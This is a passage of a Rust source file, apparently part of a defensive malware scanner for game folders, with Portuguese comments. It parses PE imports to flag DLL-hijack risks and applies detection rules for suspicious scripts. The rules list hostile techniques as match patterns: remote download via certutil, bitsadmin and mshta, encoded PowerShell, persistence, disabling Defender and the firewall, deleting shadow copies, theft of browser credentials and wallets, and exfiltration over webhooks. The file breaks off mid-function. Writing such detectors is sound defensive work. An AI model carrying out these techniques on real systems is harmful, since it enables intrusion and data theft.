//! Verificacao de dependencias PE, ativacao/evasao/exfiltracao e monitoramento de rede dos jogos.
use crate::core::proc;
use crate::core::scanners::{self, Finding, Severity, SCRIPT_EXTS};
use crate::core::tasks::TaskCtx;
use chrono::Local;
use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet, VecDeque};
use std::path::{Path, PathBuf};
use std::sync::LazyLock;
use std::time::Duration;
use walkdir::WalkDir;

// ------------------------- Parser PE (puro em Rust) -------------------------

#[derive(Debug, Clone, Default)]
pub struct PeInfo {
    pub is_64: bool,
    pub machine: u16,
    pub imports: Vec<String>,
}

fn read_u16(b: &[u8], off: usize) -> Option<u16> {
    if off + 2 > b.len() {
        return None;
    }
    Some(u16::from_le_bytes([b[off], b[off + 1]]))
}
fn read_u32(b: &[u8], off: usize) -> Option<u32> {
    if off + 4 > b.len() {
        return None;
    }
    Some(u32::from_le_bytes([
        b[off],
        b[off + 1],
        b[off + 2],
        b[off + 3],
    ]))
}

struct Section {
    va: u32,
    vsize: u32,
    raw_ptr: u32,
    raw_size: u32,
}

fn rva_to_offset(rva: u32, sections: &[Section], len: usize) -> Option<usize> {
    for s in sections {
        let span = s.vsize.max(s.raw_size);
        if rva >= s.va && rva < s.va.saturating_add(span) {
            let delta = rva - s.va;
            if delta < s.raw_size {
                let off = s.raw_ptr.checked_add(delta)? as usize;
                if off < len {
                    return Some(off);
                }
            }
        }
    }
    None
}

fn cstr_at(bytes: &[u8], off: usize, max: usize) -> Option<String> {
    if off >= bytes.len() {
        return None;
    }
    let end = bytes[off..]
        .iter()
        .position(|b| *b == 0)
        .map(|i| off + i)
        .unwrap_or(bytes.len());
    let slice = &bytes[off..end.min(off + max)];
    let s: String = slice
        .iter()
        .map(|b| {
            if (0x20..0x7f).contains(b) {
                *b as char
            } else {
                '?'
            }
        })
        .collect();
    Some(s)
}

/// Parser de imports PE32/PE32+ sem executar nada. Retorna erro em arquivos invalidos/truncados.
pub fn parse_pe_imports(bytes: &[u8]) -> Result<PeInfo, String> {
    if bytes.len() < 0x40 || &bytes[0..2] != b"MZ" {
        return Err("nao e um arquivo MZ".into());
    }
    let pe_off = read_u32(bytes, 0x3c).ok_or("DOS header truncado")? as usize;
    if pe_off + 24 > bytes.len() || &bytes[pe_off..pe_off + 4] != b"PE\0\0" {
        return Err("assinatura PE ausente".into());
    }
    let machine = read_u16(bytes, pe_off + 4).ok_or("COFF truncado")?;
    let num_sections = read_u16(bytes, pe_off + 6).ok_or("COFF truncado")? as usize;
    let size_opt = read_u16(bytes, pe_off + 20).ok_or("COFF truncado")? as usize;
    let opt = pe_off + 24;
    if opt + size_opt > bytes.len() {
        return Err("optional header truncado".into());
    }
    let magic = read_u16(bytes, opt).ok_or("optional header truncado")?;
    let (is_64, dd_off, num_rva_off) = match magic {
        0x10b => (false, opt + 96, opt + 92),
        0x20b => (true, opt + 112, opt + 108),
        _ => return Err(format!("magic PE desconhecido: 0x{magic:x}")),
    };
    let num_rva = read_u32(bytes, num_rva_off).ok_or("NumberOfRvaAndSizes ausente")? as usize;
    let sec_off = opt + size_opt;
    let mut sections = Vec::with_capacity(num_sections.min(256));
    for i in 0..num_sections.min(256) {
        let o = sec_off + i * 40;
        if o + 40 > bytes.len() {
            break;
        }
        sections.push(Section {
            vsize: read_u32(bytes, o + 8).unwrap_or(0),
            va: read_u32(bytes, o + 12).unwrap_or(0),
            raw_size: read_u32(bytes, o + 16).unwrap_or(0),
            raw_ptr: read_u32(bytes, o + 20).unwrap_or(0),
        });
    }
    let mut info = PeInfo {
        is_64,
        machine,
        imports: Vec::new(),
    };
    // DataDirectory[1] = Import Table
    if num_rva <= 1 || dd_off + 16 > bytes.len() {
        return Ok(info);
    }
    let import_rva = read_u32(bytes, dd_off + 8).unwrap_or(0);
    let import_size = read_u32(bytes, dd_off + 12).unwrap_or(0);
    if import_rva == 0 || import_size == 0 {
        return Ok(info);
    }
    let mut desc_rva = import_rva;
    let mut seen = HashSet::new();
    for _ in 0..4096 {
        let Some(desc_off) = rva_to_offset(desc_rva, &sections, bytes.len()) else {
            break;
        };
        if desc_off + 20 > bytes.len() {
            break;
        }
        let oft = read_u32(bytes, desc_off).unwrap_or(0);
        let name_rva = read_u32(bytes, desc_off + 12).unwrap_or(0);
        let ft = read_u32(bytes, desc_off + 16).unwrap_or(0);
        if oft == 0 && name_rva == 0 && ft == 0 {
            break;
        }
        if name_rva != 0 {
            if let Some(name_off) = rva_to_offset(name_rva, &sections, bytes.len()) {
                if let Some(name) = cstr_at(bytes, name_off, 256) {
                    let name = name.trim().trim_matches('\0').to_string();
                    if !name.is_empty() && !name.contains('?') && seen.insert(name.to_lowercase()) {
                        info.imports.push(name);
                    }
                }
            }
        }
        desc_rva = desc_rva.saturating_add(20);
        // protecao contra descritores fora da area de imports ou loops
        if import_size > 0
            && desc_rva.saturating_sub(import_rva) > import_size.saturating_add(20 * 4096)
        {
            break;
        }
    }
    Ok(info)
}

pub fn parse_pe_file(path: &Path) -> Result<PeInfo, String> {
    const MAX_PE_READ: u64 = 192 * 1024 * 1024;
    let meta = std::fs::metadata(path).map_err(|e| e.to_string())?;
    if meta.len() > MAX_PE_READ {
        return Err(format!(
            "arquivo PE muito grande para parser ({})",
            scanners::fmt_bytes(meta.len())
        ));
    }
    let bytes = std::fs::read(path).map_err(|e| e.to_string())?;
    parse_pe_imports(&bytes)
}

// ------------------------- Classificacao de DLLs -------------------------

const SYSTEM_DLL_STEMS: &[&str] = &[
    "kernel32",
    "kernelbase",
    "user32",
    "gdi32",
    "advapi32",
    "ntdll",
    "ole32",
    "oleaut32",
    "shell32",
    "shlwapi",
    "comctl32",
    "comdlg32",
    "ws2_32",
    "wsock32",
    "wininet",
    "winhttp",
    "crypt32",
    "bcrypt",
    "bcryptprimitives",
    "ncrypt",
    "secur32",
    "sspicli",
    "d3d9",
    "d3d10",
    "d3d11",
    "d3d12",
    "dxgi",
    "d3dcompiler_43",
    "d3dcompiler_47",
    "d2d1",
    "dwrite",
    "dcomp",
    "xinput1_3",
    "xinput1_4",
    "xinput9_1_0",
    "xaudio2_7",
    "xaudio2_8",
    "xaudio2_9",
    "winmm",
    "opengl32",
    "glu32",
    "version",
    "rpcrt4",
    "setupapi",
    "wintrust",
    "psapi",
    "dbghelp",
    "imm32",
    "uxtheme",
    "dwmapi",
    "dnsapi",
    "iphlpapi",
    "mscoree",
    "msvfw32",
    "avifil32",
    "winspool",
    "userenv",
    "propsys",
    "cfgmgr32",
    "powrprof",
    "wtsapi32",
    "netapi32",
    "mpr",
    "credui",
    "wldap32",
    "wbemprox",
    "wbemuuid",
    "oleacc",
    "uiautomationcore",
    "msimg32",
    "ucrtbase",
    "vcruntime140",
    "vcruntime140_1",
    "msvcp140",
    "msvcp140_1",
    "msvcp140_2",
    "msvcp140_atomic_wait",
    "msvcp140_codecvt_ids",
    "concrt140",
    "vcomp140",
    "mfc140",
    "mfc140u",
    "mfcm140",
    "mfcm140u",
    "combase",
    "bcrypt",
    "cabinet",
    "imagehlp",
    "urlmon",
    "mshtml",
    "normaliz",
    "reactos",
    "ntoskrnl",
];
const SYSTEM_DLL_PREFIXES: &[&str] = &[
    "api-ms-win-",
    "ext-ms-win-",
    "vcruntime",
    "msvcp",
    "ucrtbase",
    "mfc",
    "concrt",
    "vcomp",
    "xinput",
    "xaudio",
    "d3d",
    "dxgi",
    "dcomp",
    "dwrite",
    "d2d1",
    "mfplat",
    "mfreadwrite",
    "mf",
];

pub fn is_system_dll(name: &str) -> bool {
    let base = name
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or(name)
        .to_lowercase();
    let stem = base.strip_suffix(".dll").unwrap_or(&base);
    if SYSTEM_DLL_STEMS.contains(&stem) || SYSTEM_DLL_PREFIXES.iter().any(|p| stem.starts_with(p)) {
        return true;
    }
    system32_has(&base)
}

/// Existe uma DLL com esse nome em `%SystemRoot%\System32` ou `SysWOW64`? (cache em memoria)
/// Cobre DLLs de sistema fora da allowlist manual (msvcrt, dsound, dinput8, msvcr100 etc.),
/// evitando `dll_ausente`/suspeita em jogos legitimos. O diretorio do jogo tem precedencia
/// na busca do Windows, e e por isso que DLL local com nome de sistema ainda gera achado baixo.
fn system32_has(base_lower: &str) -> bool {
    use std::sync::OnceLock;
    static SYS_NAMES: OnceLock<std::collections::HashSet<String>> = OnceLock::new();
    let set = SYS_NAMES.get_or_init(|| {
        let mut s = std::collections::HashSet::new();
        let root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
        for sub in ["System32", "SysWOW64"] {
            if let Ok(rd) = std::fs::read_dir(PathBuf::from(&root).join(sub)) {
                for e in rd.flatten() {
                    if let Some(n) = e.file_name().to_str() {
                        s.insert(n.to_lowercase());
                    }
                }
            }
        }
        s
    });
    set.contains(base_lower)
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DllImport {
    pub name: String,
    /// "sistema" | "local" | "ausente"
    pub kind: String,
    #[serde(default)]
    pub found_path: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ExeDeps {
    pub path: String,
    pub rel_path: String,
    pub arch: String,
    pub imports: Vec<DllImport>,
    #[serde(default)]
    pub error: Option<String>,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct ImportsSummary {
    pub executables: usize,
    pub imports_total: usize,
    pub system: usize,
    pub local: usize,
    pub absent: usize,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct Indicators {
    pub urls: Vec<String>,
    pub ips: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DependencyReport {
    pub generated_at: String,
    pub scanned_pe: usize,
    pub parse_errors: usize,
    pub imports_summary: ImportsSummary,
    pub executables: Vec<ExeDeps>,
    pub script_files_scanned: usize,
    pub installers: Vec<String>,
    pub activators: Vec<String>,
    pub indicators: Indicators,
    pub findings: Vec<Finding>,
    pub notes: Vec<String>,
}

/// Gera achados a partir de imports de um executavel (funcao pura para testes).
pub fn dependency_findings_for(
    rel_exe: &str,
    exe_path: &Path,
    imports: &[DllImport],
) -> Vec<Finding> {
    let mut out = Vec::new();
    for imp in imports {
        if imp.kind == "ausente" {
            out.push(Finding::new(
                "dependencia",
                Severity::Medium,
                "dll_ausente",
                "Dependência não encontrada na pasta do jogo",
                format!("'{}' importa '{}', que não é DLL de sistema nem existe na pasta do jogo; o Windows vai procurar em System32/PATH (risco de DLL hijack se o nome não for confiável).", rel_exe, imp.name),
                Some(exe_path),
            ));
        } else if imp.kind == "local" {
            // DLL local com nome parecido com DLL de sistema (possivel proxy/hijack) => baixo
            let base = imp
                .name
                .rsplit(['\\', '/'])
                .next()
                .unwrap_or(&imp.name)
                .to_lowercase();
            let looks_system = base.starts_with("version.")
                || base.starts_with("winmm.")
                || base.starts_with("d3d")
                || base.starts_with("dxgi")
                || base.starts_with("xinput");
            if looks_system {
                out.push(Finding::new(
                    "dependencia",
                    Severity::Low,
                    "dll_local_system_like",
                    "DLL local com nome de DLL de sistema",
                    format!("'{}' importa '{}' da própria pasta do jogo (nome típico de DLL do Windows). Pode ser legítimo (wrapper), mas merece atenção.", rel_exe, imp.name),
                    imp.found_path.as_ref().map(PathBuf::from).as_deref().or(Some(exe_path)),
                ));
            }
        }
    }
    out
}

fn looks_like_activator_file(_rel: &str, name: &str) -> bool {
    // Somente o NOME do arquivo: pasta "Patch"/"Ativadores" nao transforma o jogo inteiro em ativador.
    scanners::is_activator_name(name)
}

fn looks_like_installer_file(name: &str) -> bool {
    scanners::is_installer_name(name)
}

/// Analisa dependencias (imports PE), ativadores/scripts/instaladores, evasao/exfiltracao e indicadores.
pub fn analyze_dependencies(
    root: &Path,
    signatures: Option<&HashMap<String, String>>,
    task: Option<&TaskCtx>,
    progress: &mut dyn FnMut(usize, usize, &str),
) -> Result<DependencyReport, String> {
    if !root.is_dir() {
        return Err(format!("pasta nao encontrada: {}", root.display()));
    }
    let files: Vec<PathBuf> = WalkDir::new(root)
        .follow_links(false)
        .into_iter()
        .filter_map(Result::ok)
        .filter(|e| e.file_type().is_file())
        .map(|e| e.path().to_path_buf())
        .collect();
    // mapa de basenames locais (case-insensitive)
    let mut local_by_name: HashMap<String, PathBuf> = HashMap::new();
    for f in &files {
        if let Some(n) = f.file_name().and_then(|s| s.to_str()) {
            local_by_name
                .entry(n.to_lowercase())
                .or_insert_with(|| f.clone());
        }
    }
    let rel_of = |p: &Path| {
        p.strip_prefix(root)
            .unwrap_or(p)
            .to_string_lossy()
            .replace('/', "\\")
    };

    let pe_files: Vec<&PathBuf> = files
        .iter()
        .filter(|p| {
            let e = scanners::ext_of(p);
            (e == "exe" || e == "dll") && scanners::is_pe_file(p)
        })
        .collect();
    let total_steps = pe_files.len() + files.len();
    let mut step = 0usize;
    let mut executables: Vec<ExeDeps> = Vec::new();
    let mut summary = ImportsSummary::default();
    let mut findings: Vec<Finding> = Vec::new();
    let mut parse_errors = 0usize;
    let mut notes = Vec::new();

    for p in &pe_files {
        if task.map(|t| t.cancelled()).unwrap_or(false) {
            return Err("cancelado".into());
        }
        step += 1;
        if step % 10 == 0 || step >= total_steps {
            progress(step, total_steps, "Lendo imports PE");
        }
        let rel = rel_of(p);
        match parse_pe_file(p) {
            Ok(info) => {
                let mut imports = Vec::new();
                for name in info.imports {
                    let base = name
                        .rsplit(['\\', '/'])
                        .next()
                        .unwrap_or(&name)
                        .to_lowercase();
                    let (kind, found) = if is_system_dll(&name) || system32_has(&base) {
                        ("sistema", None)
                    } else if let Some(lp) = local_by_name.get(&base) {
                        ("local", Some(lp.to_string_lossy().into_owned()))
                    } else {
                        ("ausente", None)
                    };
                    if kind == "sistema" {
                        summary.system += 1;
                    } else if kind == "local" {
                        summary.local += 1;
                    } else {
                        summary.absent += 1;
                    }
                    summary.imports_total += 1;
                    imports.push(DllImport {
                        name,
                        kind: kind.to_string(),
                        found_path: found,
                    });
                }
                findings.extend(dependency_findings_for(&rel, p, &imports));
                executables.push(ExeDeps {
                    path: p.to_string_lossy().into_owned(),
                    rel_path: rel.clone(),
                    arch: if info.is_64 {
                        "x64".into()
                    } else {
                        "x86".into()
                    },
                    imports,
                    error: None,
                });
                summary.executables += 1;
            }
            Err(e) => {
                parse_errors += 1;
                executables.push(ExeDeps {
                    path: p.to_string_lossy().into_owned(),
                    rel_path: rel,
                    arch: "?".into(),
                    imports: vec![],
                    error: Some(e),
                });
            }
        }
    }

    // ---------- Ativacao / scripts / instaladores ----------
    let mut script_files_scanned = 0usize;
    let mut installers: Vec<String> = Vec::new();
    let mut activators: Vec<String> = Vec::new();
    let mut urls: BTreeSet<String> = BTreeSet::new();
    let mut ips: BTreeSet<String> = BTreeSet::new();
    let mut installer_paths: Vec<PathBuf> = Vec::new();
    let mut seen_findings: HashSet<(String, String)> = HashSet::new();

    for p in &files {
        if task.map(|t| t.cancelled()).unwrap_or(false) {
            return Err("cancelado".into());
        }
        step += 1;
        if step % 50 == 0 || step >= total_steps {
            progress(step, total_steps, "Analisando scripts e ativadores");
        }
        let name = p
            .file_name()
            .and_then(|s| s.to_str())
            .unwrap_or("")
            .to_string();
        let ext = scanners::ext_of(p);
        let rel = rel_of(p);
        let is_script = SCRIPT_EXTS.contains(&ext.as_str()) && ext != "lnk"; // .lnk fica nas heuristicas locais
        let is_installer = ext == "exe" && looks_like_installer_file(&name);
        let is_activator = (ext == "exe" || is_script) && looks_like_activator_file(&rel, &name);
        if !is_script && !is_installer && !is_activator {
            continue;
        }
        if is_installer {
            installers.push(rel.clone());
            installer_paths.push(p.clone());
        }
        if is_activator {
            activators.push(rel.clone());
        }
        if std::fs::metadata(p).is_err() {
            continue;
        }
        let is_pe = !is_script && scanners::is_pe_file(p);
        let raw = scanners::read_head(
            p,
            if is_pe {
                4 * 1024 * 1024
            } else {
                2 * 1024 * 1024
            },
        );
        let text = if is_script {
            decode_text(&raw)
        } else {
            extract_binary_strings(&raw)
        };
        let hay = if text.len() > 2 * 1024 * 1024 {
            // Corta em fronteira de caractere UTF-8 (texto pode vir de UTF-16/acentos): fatiar por
            // byte com multibyte na borda daria panic — e no release panic = "abort".
            const MID: usize = 1024 * 1024;
            let mut start = MID;
            while start > 0 && !text.is_char_boundary(start) {
                start -= 1;
            }
            let mut end = text.len() - MID;
            while end < text.len() && !text.is_char_boundary(end) {
                end += 1;
            }
            format!("{}\n{}", &text[..start], &text[end..])
        } else {
            text
        };
        script_files_scanned += 1;
        let hits = detect_behavior_rules(&hay);
        let sha = scanners::sha256_bytes(&raw);
        let signature = signatures
            .and_then(|s| s.get(&p.to_string_lossy().to_string()))
            .map(String::as_str);
        for h in hits {
            let key = (h.rule.to_string(), p.to_string_lossy().into_owned());
            if seen_findings.insert(key) {
                let (severity, signature_context) =
                    signed_installer_rule_severity(h.rule, signature, h.severity);
                let detail = if signature_context {
                    format!("{} A assinatura Authenticode foi validada pelo Windows; o sinal permanece visível como informativo e não eleva sozinho o veredito.", h.detail)
                } else {
                    h.detail.clone()
                };
                let mut f = Finding::new(
                    "ativacao",
                    severity,
                    h.rule,
                    h.title,
                    format!("{} Arquivo: {}", detail, rel),
                    Some(p),
                );
                f.hash = Some(sha.clone());
                findings.push(f);
            }
        }
        // Indicadores: URLs sempre; IPs apenas de scripts/configs (evita ruido de versao em PE).
        for u in extract_urls(&hay) {
            urls.insert(u);
        }
        if is_script {
            for ip in extract_ips(&hay) {
                ips.insert(ip);
            }
            if let Some(raw_ip_url) = first_raw_ip_url(&hay) {
                let key = ("url_raw_ip".to_string(), p.to_string_lossy().into_owned());
                if seen_findings.insert(key) {
                    let mut f = Finding::new("ativacao", Severity::Medium, "url_raw_ip", "Script aponta para URL com IP bruto",
                        format!("O script '{}' contém URL usando endereço IP direto ({}), comum em downloaders/C2.", rel, raw_ip_url), Some(p));
                    f.hash = Some(sha.clone());
                    findings.push(f);
                }
            }
        }
    }

    // Assinaturas de instaladores/ativadores PE
    if task.map(|t| t.cancelled()).unwrap_or(false) {
        return Err("cancelado".into());
    }
    let sigs_owned: HashMap<String, String>;
    let sigs: &HashMap<String, String> = if let Some(s) = signatures {
        s
    } else {
        // Sem mapa de assinaturas: consulta os instaladores em lote (com cancelamento).
        sigs_owned = scanners::authenticode_batch_with_progress(&installer_paths, task, progress)?;
        &sigs_owned
    };
    for p in &installer_paths {
        let key = p.to_string_lossy().to_string();
        if let Some(status) = sigs.get(&key) {
            if status != "Valid" {
                let rel = rel_of(p);
                let f = Finding::new("assinatura", Severity::Low, "installer_unsigned",
                    "Instalador/redistribuível sem assinatura válida",
                    format!("'{}' tem assinatura Authenticode '{}'; redistribuíveis legítimos costumam ser assinados.", rel, status), Some(p));
                findings.push(f);
            }
        }
    }

    // dedupe de achados por (rule, path, detail) e ordena por severidade desc
    let mut seen = HashSet::new();
    findings.retain(|f| {
        seen.insert(format!(
            "{}|{}|{}",
            f.rule,
            f.path.clone().unwrap_or_default(),
            f.title
        ))
    });
    findings.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then_with(|| a.rule.cmp(&b.rule))
    });

    if parse_errors > 0 {
        notes.push(format!("{parse_errors} arquivo(s) .exe/.dll não puderam ser lidos pelo parser PE (ex.: .NET gerenciado ou truncado)."));
    }
    progress(
        total_steps.max(1),
        total_steps.max(1),
        "Dependências analisadas",
    );

    Ok(DependencyReport {
        generated_at: Local::now().to_rfc3339(),
        scanned_pe: pe_files.len(),
        parse_errors,
        imports_summary: summary,
        executables,
        script_files_scanned,
        installers,
        activators,
        indicators: Indicators {
            urls: urls.into_iter().collect(),
            ips: ips.into_iter().collect(),
        },
        findings,
        notes,
    })
}

// ------------------------- Regras de comportamento -------------------------

#[derive(Debug, Clone)]
pub struct RuleHit {
    pub rule: &'static str,
    pub category: &'static str,
    pub severity: Severity,
    pub title: &'static str,
    pub detail: String,
}

/// Reduz somente heurísticas genéricas quando o Windows validou a cadeia
/// Authenticode do PE. A evidência continua visível no relatório.
fn signed_installer_rule_severity(
    rule: &str,
    signature: Option<&str>,
    base: Severity,
) -> (Severity, bool) {
    let contextual =
        signature == Some("Valid") && matches!(rule, "persist_runkey" | "remote_exec_chain");
    if contextual {
        (Severity::Info, true)
    } else {
        (base, false)
    }
}

fn has_any(text: &str, needles: &[&str]) -> bool {
    needles.iter().any(|n| text.contains(n))
}

/// Regras puras de ativacao/download/persistencia/evasao/exfiltracao sobre texto em minusculas.
pub fn detect_behavior_rules(text: &str) -> Vec<RuleHit> {
    let t = text.to_lowercase();
    let mut hits = Vec::new();
    let mut push = |rule: &'static str,
                    category: &'static str,
                    severity: Severity,
                    title: &'static str,
                    detail: &str| {
        hits.push(RuleHit {
            rule,
            category,
            severity,
            title,
            detail: detail.to_string(),
        });
    };

    // ---- download / execucao remota ----
    if has_any(
        &t,
        &[
            "invoke-webrequest",
            "downloadfile(",
            "downloadstring(",
            "webclient",
            "start-bitstransfer",
            "certutil -urlcache",
            "certutil.exe -urlcache",
            "certutil -decode",
            "bitsadmin /transfer",
            "bitsadmin.exe /transfer",
            "mshta http",
            "mshta.exe http",
            "mshta javascript:",
        ],
    ) {
        push("download_remote", "download", Severity::High, "Download/execução remota",
            "Assinatura de download remoto (Invoke-WebRequest/WebClient/certutil/bitsadmin/mshta) encontrada no arquivo.");
    }
    if (t.contains("rundll32") || t.contains("regsvr32"))
        && (t.contains("http://") || t.contains("https://") || t.contains("scrobj.dll"))
    {
        push("remote_exec_chain", "download", Severity::High, "Execução remota via rundll32/regsvr32",
            "Chamada a rundll32/regsvr32 combinada com URL ou scrobj.dll (técnica comum de downloader).");
    }
    if has_any(&t, &["-encodedcommand", " -enc ", " -enc\t", " -encoded "])
        || (t.contains("frombase64string")
            && has_any(&t, &["powershell", "iex", "invoke-expression"]))
    {
        push("powershell_encoded", "download", Severity::High, "PowerShell com comando codificado",
            "Uso de -EncodedCommand ou FromBase64String com PowerShell/IEX (ofuscação para executar payload).");
    }
    if has_any(&t, &["curl ", "curl.exe", "wget ", "wget.exe"])
        && (t.contains("http://") || t.contains("https://"))
        && has_any(&t, &[" -o ", " -outfile", " -O ", " > ", "|"])
    {
        push(
            "shell_download",
            "download",
            Severity::High,
            "Download via curl/wget",
            "Chamada a curl/wget com URL e gravação/pipe de saída.",
        );
    }
    // ---- persistencia ----
    if has_any(
        &t,
        &[
            "schtasks /create",
            "schtasks.exe /create",
            "schtasks.exe /create",
            "register-scheduledtask",
        ],
    ) {
        push(
            "persist_schtasks",
            "persistencia",
            Severity::High,
            "Persistência via tarefa agendada",
            "Criação de tarefa agendada (schtasks /create ou Register-ScheduledTask).",
        );
    }
    if t.contains("currentversion\\run") || t.contains("currentversion/run") {
        push(
            "persist_runkey",
            "persistencia",
            Severity::High,
            "Persistência via chave Run",
            "Referência a CurrentVersion\\Run (inicialização automática no logon).",
        );
    }
    if has_any(
        &t,
        &[
            "start menu\\programs\\startup",
            "start menu/programs/startup",
            "\\startup\\",
            "/startup/",
        ],
    ) {
        push(
            "persist_startup",
            "persistencia",
            Severity::Medium,
            "Cópia para pasta Startup",
            "Referência à pasta Startup do menu Iniciar (persistência no logon).",
        );
    }
    if has_any(&t, &["sc create", "sc.exe create", "new-service"]) {
        push(
            "persist_service",
            "persistencia",
            Severity::High,
            "Persistência via serviço",
            "Criação de serviço do Windows (sc create / New-Service).",
        );
    }
    // ---- evasao / defesa ----
    if (t.contains("add-mppreference") || t.contains("set-mppreference"))
        && has_any(
            &t,
            &[
                "exclusionpath",
                "exclusionprocess",
                "exclusionextension",
                "disablerealtimemonitoring",
                "disablescriptscanning",
                "disablebehaviormonitoring",
                "disableioavprotection",
            ],
        )
    {
        push("evasion_defender", "evasao", Severity::High, "Tentativa de desativar/excluir do Microsoft Defender",
            "Uso de Add-MpPreference/Set-MpPreference para exclusão ou desativação da proteção em tempo real.");
    }
    if has_any(&t, &["netsh advfirewall", "netsh.exe advfirewall"])
        && has_any(&t, &["state off", "opmode"])
    {
        push(
            "evasion_firewall",
            "evasao",
            Severity::High,
            "Tentativa de desligar o firewall",
            "Comando netsh advfirewall para desativar o firewall do Windows.",
        );
    }
    if t.contains("bcdedit") && t.contains("testsigning") {
        push(
            "evasion_testsigning",
            "evasao",
            Severity::High,
            "Habilitação de Test Signing",
            "bcdedit com testsigning (permite carregar drivers não assinados).",
        );
    }
    if has_any(
        &t,
        &[
            "vssadmin delete shadows",
            "vssadmin.exe delete shadows",
            "wmic shadowcopy delete",
            "delete shadows /all",
        ],
    ) {
        push(
            "evasion_shadows",
            "evasao",
            Severity::High,
            "Exclusão de cópias de sombra",
            "Comando para apagar cópias de sombra/backups (típico de ransomware).",
        );
    }
    if has_any(&t, &["wevtutil cl", "wevtutil.exe cl", "clear-eventlog"]) {
        push(
            "evasion_logs",
            "evasao",
            Severity::Medium,
            "Limpeza de logs de eventos",
            "wevtutil cl / Clear-EventLog (apaga rastros).",
        );
    }
    // ---- coleta / exfiltracao ----
    if t.contains("login data")
        || t.contains("local state") && has_any(&t, &["chrome", "edge", "browser", "leveldb"])
        || t.contains("wallet.dat")
        || (t.contains("cookies")
            && has_any(
                &t,
                &[
                    "appdata",
                    "chrome",
                    "edge",
                    "firefox",
                    "copy-item",
                    "sqlite",
                ],
            ))
    {
        push("exfil_browser", "exfiltracao", Severity::High, "Coleta de dados de navegador/carteira",
            "Referência a Login Data/Cookies/Local State/wallet.dat (credenciais, sessões ou criptomoedas).");
    }
    if has_any(
        &t,
        &[
            "get-clipboard",
            "clipboard::gettext",
            "clipboard.gettext",
            "windows.forms.clipboard",
        ],
    ) {
        push(
            "exfil_clipboard",
            "exfiltracao",
            Severity::High,
            "Leitura da área de transferência",
            "Acesso ao clipboard (coleta de senhas/valores copiados).",
        );
    }
    if has_any(
        &t,
        &[
            "discord.com/api/webhooks",
            "discordapp.com/api/webhooks",
            "api.telegram.org",
            "pastebin.com/raw",
            "pastebin.com/api",
            "ngrok.io",
            "ngrok-free.app",
            "webhook.site",
            "transfer.sh",
            "anonfiles",
        ],
    ) {
        push("exfil_webhook", "exfiltracao", Severity::High, "Envio para webhook/serviço de exfiltração",
            "URL de webhook Discord/Telegram ou serviço de paste/túnel (canal típico de exfiltração).");
    }
    if has_any(
        &t,
        &[
            "uploadfile(",
            "uploadstring(",
            "uploaddata(",
            "uploadvalues(",
            "uploadfile",
            "uploadstring",
        ],
    ) || (has_any(&t, &["invoke-restmethod", "invoke-webrequest"])
        && has_any(&t, &["-method post", "-method 'post'", "method post"]))
    {
        push(
            "exfil_upload",
            "exfiltracao",
            Severity::High,
            "Upload/envio de dados via HTTP",
            "Chamada de upload HTTP (UploadFile/UploadString/Invoke-RestMethod -Method Post).",
        );
    }
    hits
}

pub fn decode_text(bytes: &[u8]) -> String {
    if bytes.len() >= 2 && bytes[0] == 0xff && bytes[1] == 0xfe {
        return decode_utf16le(&bytes[2..]);
    }
    if bytes.len() >= 2 && bytes[0] == 0xfe && bytes[1] == 0xff {
        let mut s = String::new();
        let mut i = 2;
        while i + 1 < bytes.len() {
            let c = u16::from_be_bytes([bytes[i], bytes[i + 1]]);
            if c != 0 {
                s.push(char::from_u32(c as u32).unwrap_or(' '));
            }
            i += 2;
        }
        return s;
    }
    // heuristica: muitos zeros em posicoes impares => UTF-16LE sem BOM
    if bytes.len() >= 8 {
        let sample = &bytes[..bytes.len().min(512)];
        let odd_zero = sample
            .iter()
            .skip(1)
            .step_by(2)
            .filter(|b| **b == 0)
            .count();
        let pairs = sample.len() / 2;
        if pairs > 4 && odd_zero * 3 > pairs * 2 {
            return decode_utf16le(bytes);
        }
    }
    String::from_utf8_lossy(bytes).into_owned()
}

fn decode_utf16le(bytes: &[u8]) -> String {
    let mut s = String::new();
    let mut i = 0;
    while i + 1 < bytes.len() {
        let c = u16::from_le_bytes([bytes[i], bytes[i + 1]]);
        if c != 0 {
            s.push(char::from_u32(c as u32).unwrap_or(' '));
        }
        i += 2;
    }
    s
}

/// Extrai strings ASCII e UTF-16LE imprimiveis de um binario (para achar URLs/comandos embutidos).
pub fn extract_binary_strings(bytes: &[u8]) -> String {
    let mut out = String::new();
    let mut cur = String::new();
    for b in bytes {
        if (0x20..0x7f).contains(b) || *b == b'\t' {
            cur.push(*b as char);
        } else {
            if cur.len() >= 5 {
                out.push_str(&cur);
                out.push('\n');
            }
            cur.clear();
        }
        if out.len() > 2 * 1024 * 1024 {
            break;
        }
    }
    if cur.len() >= 5 {
        out.push_str(&cur);
        out.push('\n');
    }
    // UTF-16LE
    let mut cur16 = String::new();
    let mut i = 0;
    while i + 1 < bytes.len() && out.len() < 3 * 1024 * 1024 {
        let c = u16::from_le_bytes([bytes[i], bytes[i + 1]]);
        if c >= 0x20 && c < 0x7f {
            cur16.push(c as u8 as char);
        } else {
            if cur16.len() >= 5 {
                out.push_str(&cur16);
                out.push('\n');
            }
            cur16.clear();
        }
        i += 2;
    }
    if cur16.len() >= 5 {
        out.push_str(&cur16);
        out.push('\n');
    }
    out
}

static RE_URL: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"https?://[^\s"'<>()\[\]{}]+"#).unwrap());
static RE_IP: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\b(?:\d{1,3}\.){3}\d{1,3}\b").unwrap());
static RE_RAW_IP_URL: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"https?://(?:\d{1,3}\.){3}\d{1,3}(?::\d+)?[^\s"'<>()\[\]{}]*"#).unwrap()
});

pub fn extract_urls(text: &str) -> Vec<String> {
    let mut set = BTreeSet::new();
    for m in RE_URL.find_iter(text) {
        let u = m.as_str().trim_end_matches(|c: char| {
